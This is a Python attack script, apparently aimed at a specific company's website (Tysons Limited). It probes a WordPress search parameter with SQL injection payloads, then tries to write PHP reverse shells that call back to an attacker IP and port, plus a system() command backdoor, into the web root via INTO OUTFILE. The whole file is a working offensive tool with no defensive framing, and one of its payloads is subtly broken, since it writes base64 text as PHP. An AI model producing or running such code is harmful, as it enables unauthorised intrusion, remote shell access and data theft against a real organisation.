#!/usr/bin/env python3
"""
Tysons Limited - SQL Injection Reverse Shell
"""

import requests
import time
import hashlib
import base64
import re

class SQLInjectReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        
    def find_injection_point(self):
        """Find SQL injection point"""
        
        injection_points = []
        
        # Test for SQL injection in search
        test_payloads = [
            "' OR 1=1-- -",
            "1' AND 1=1-- -",
            "' UNION SELECT NULL-- -",
            "1' AND SLEEP(5)-- -",
        ]
        
        for payload in test_payloads:
            test_url = f"{self.target}/?s={payload}"
            
            try:
                start_time = time.time()
                response = self.session.get(test_url, timeout=5)
                elapsed = time.time() - start_time
                
                # Check for SQL errors
                if 'mysql' in response.text.lower() or 'sql' in response.text.lower():
                    injection_points.append({
                        'url': test_url,
                        'payload': payload,
                        'type': 'error_based'
                    })
                
                # Time-based detection
                if elapsed > 4:
                    injection_points.append({
                        'url': test_url,
                        'payload': payload,
                        'type': 'time_based'
                    })
                    
            except Exception as e:
                pass
        
        return injection_points
    
    def write_shell_via_sqli(self, injection_point):
        """Write reverse shell via SQL injection"""
        
        if not injection_point:
            return False
        
        # Create reverse shell
        shell_code = f'''<?php
        $sock=fsockopen("{self.ip}",{self.port});
        $proc=proc_open("/bin/sh -i", array(0=>$sock,1=>$sock,2=>$sock),$pipes);
        ?>'''
        
        # Encode shell
        encoded_shell = base64.b64encode(shell_code.encode()).decode()
        
        # SQL injection to write file
        sql_payloads = [
            f"""1' UNION SELECT "{encoded_shell}" INTO OUTFILE '/var/www/html/wp-content/uploads/shell.php'-- -""",
            f"""1' UNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/wp-content/uploads/backdoor.php'-- -""",
            f"""1' UNION SELECT "<?php $s=fsockopen('{self.ip}',{self.port}); while(!feof($s)){{$c=fgets($s); if($c=='exit')break; system($c);}} ?>" INTO OUTFILE '/tmp/shell.php'-- -""",
        ]
        
        for payload in sql_payloads:
            test_url = f"{self.target}/?s={payload}"
            
            try:
                response = self.session.get(test_url, timeout=5)
                
                if response.status_code == 200:
                    print(f"[+] SQL injection executed: {payload[:50]}...")
                    
                    # Check if shell was written
                    shell_url = f"{self.target}/wp-content/uploads/shell.php"
                    test_response = self.session.get(shell_url)
                    
                    if test_response.status_code == 200:
                        print(f"[+] Shell found at: {shell_url}")
                        return shell_url
                        
            except Exception as e:
                pass
        
        return None
    
    def execute(self):
        """Main execution"""
        
        print("="*60)
        print("🎯 Tysons Limited - SQL Injection Reverse Shell")
        print("="*60)
        print(f"Target: {self.target}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*60)
        
        # Find injection point
        print("\n[*] Searching for SQL injection...")
        injection_points = self.find_injection_point()
        
        if injection_points:
            print(f"[!] Found {len(injection_points)} injection points")
            
            for point in injection_points:
                print(f"    - {point['url']}")
                
                # Try to write shell
                shell_url = self.write_shell_via_sqli(point)
                if shell_url:
                    print(f"\n[+] Reverse shell uploaded!")
                    print(f"[+] Access: {shell_url}")
                    break
        else:
            print("[-] No SQL injection points found")

# Execute
if __name__ == "__main__":
    attacker_ip = "0.0.0.0"
    attacker_port = 4444
    
    shell = SQLInjectReverseShell("https://www.tysons.co.ke/properties", attacker_ip, attacker_port)
    shell.execute()
